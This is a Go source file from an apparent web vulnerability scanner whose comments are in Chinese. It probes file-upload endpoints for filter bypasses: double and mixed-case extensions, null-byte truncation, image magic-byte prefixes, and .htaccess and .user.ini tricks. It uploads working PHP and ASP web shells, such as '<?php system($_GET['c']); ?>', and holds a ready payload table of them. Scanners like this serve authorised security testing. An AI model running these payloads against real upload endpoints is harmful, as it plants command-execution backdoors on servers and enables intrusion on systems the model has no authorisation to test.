// Package vuln_web: upload.go 上传绕过变种（双扩展名/空字节/魔术字节/大小写）。
// 集中定义上传绕过 payload 与策略函数，供 file_upload.go 调用。
package vuln_web

import (
	"fmt"
	"strings"
	"time"

	"gosm/lib/config"
	"gosm/lib/core"
)

// UploadBypassScanner 上传绕过扫描器
type UploadBypassScanner struct{}

// NewUploadBypassScanner 创建扫描器
func NewUploadBypassScanner() *UploadBypassScanner {
	return &UploadBypassScanner{}
}

// ScanBypass 对已知上传端点执行绕过变种检测
// delegate 是底层实际执行上传的函数（由 file_upload.go 提供）
func (u *UploadBypassScanner) ScanBypass(uploadURL, field string, delegate func(url, field, filename, content, mime string) *core.Vulnerability) []core.Vulnerability {
	var vulns []core.Vulnerability
	webShellContent := config.UploadWebShellContent["php"]

	// 1. 双扩展名（绕过黑名单）
	for _, ext := range config.UploadBypassDoubleExtensions {
		if v := delegate(uploadURL, field, ext, webShellContent, "image/jpeg"); v != nil {
			vulns = append(vulns, *v)
			break
		}
	}

	// 2. 大小写扩展名
	for _, ext := range config.UploadBypassCaseExtensions {
		if v := delegate(uploadURL, field, "shell"+ext, webShellContent, "application/octet-stream"); v != nil {
			vulns = append(vulns, *v)
			break
		}
	}

	// 3. 空字节截断
	nullPayloads := []string{
		"shell.php\x00.jpg",
		"shell.php%00.jpg",
		"shell.aspx\x00.png",
		"shell.jsp\x00.gif",
	}
	for _, fn := range nullPayloads {
		if v := delegate(uploadURL, field, fn, webShellContent, "image/jpeg"); v != nil {
			vulns = append(vulns, *v)
			break
		}
	}

	// 4. 魔术字节伪造（图片头部 + 后续 PHP）
	for _, mb := range config.UploadMagicBytes {
		// 拼接图片头 + WebShell 内容
		fakeContent := string(mb) + webShellContent
		if v := delegate(uploadURL, field, "shell.php", fakeContent, "image/jpeg"); v != nil {
			vulns = append(vulns, core.Vulnerability{
				Name:        "文件上传（魔术字节绕过）",
				Severity:    "critical",
				Category:    "FileUpload",
				Target:      uploadURL,
				Evidence:    "magic_bytes_prefix=" + fmt.Sprintf("%x", mb[:min(8, len(mb))]),
				Description: "上传端点仅检查文件头部魔术字节，可通过图片头 + WebShell 内容绕过",
				Remediation: "解析文件真实结构（如使用图像库解码）；限制上传后文件执行权限；将上传与 Web 服务隔离。",
				References:  []string{"https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload"},
				Discovered:  time.Now().Unix(),
			})
			break
		}
	}

	return vulns
}

// UploadBypassPayloads 上传绕过 payload 集合（供调用方直接遍历）
var UploadBypassPayloads = []struct {
	Filename string
	Mime     string
	Content  string
	Strategy string
}{
	{"shell.php.jpg", "image/jpeg", "<?php system($_GET['c']); ?>", "double_ext"},
	{"shell.PHP", "application/octet-stream", "<?php system($_GET['c']); ?>", "case"},
	{"shell.pHp", "application/octet-stream", "<?php system($_GET['c']); ?>", "case"},
	{"shell.php3", "application/octet-stream", "<?php system($_GET['c']); ?>", "alt_ext"},
	{"shell.php5", "application/octet-stream", "<?php system($_GET['c']); ?>", "alt_ext"},
	{"shell.phtml", "application/octet-stream", "<?php system($_GET['c']); ?>", "alt_ext"},
	{"shell.phar", "application/octet-stream", "<?php system($_GET['c']); ?>", "alt_ext"},
	{"shell.asp;.jpg", "image/jpeg", "<%eval(request(\"c\"))%>", "asp_semicolon"},
	{"shell.aspx;.jpg", "image/jpeg", "<%Response.Write(\"xss\")%>", "aspx_semicolon"},
	{".htaccess", "text/plain", "AddType application/x-httpd-php .jpg", "htaccess"},
	{".user.ini", "text/plain", "auto_prepend_file=shell.jpg", "user_ini"},
}

// FilterByStrategy 按策略过滤 payload
func FilterByStrategy(strategy string) []struct {
	Filename string
	Mime     string
	Content  string
	Strategy string
} {
	var out []struct {
		Filename string
		Mime     string
		Content  string
		Strategy string
	}
	for _, p := range UploadBypassPayloads {
		if strategy == "" || p.Strategy == strategy {
			out = append(out, p)
		}
	}
	return out
}

// BypassSummary 输出绕过 payload 摘要（供报告使用）
func BypassSummary() string {
	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("共 %d 个上传绕过 payload，覆盖策略：", len(UploadBypassPayloads)))
	strategies := map[string]bool{}
	for _, p := range UploadBypassPayloads {
		strategies[p.Strategy] = true
	}
	var keys []string
	for k := range strategies {
		keys = append(keys, k)
	}
	sb.WriteString(strings.Join(keys, ", "))
	return sb.String()
}
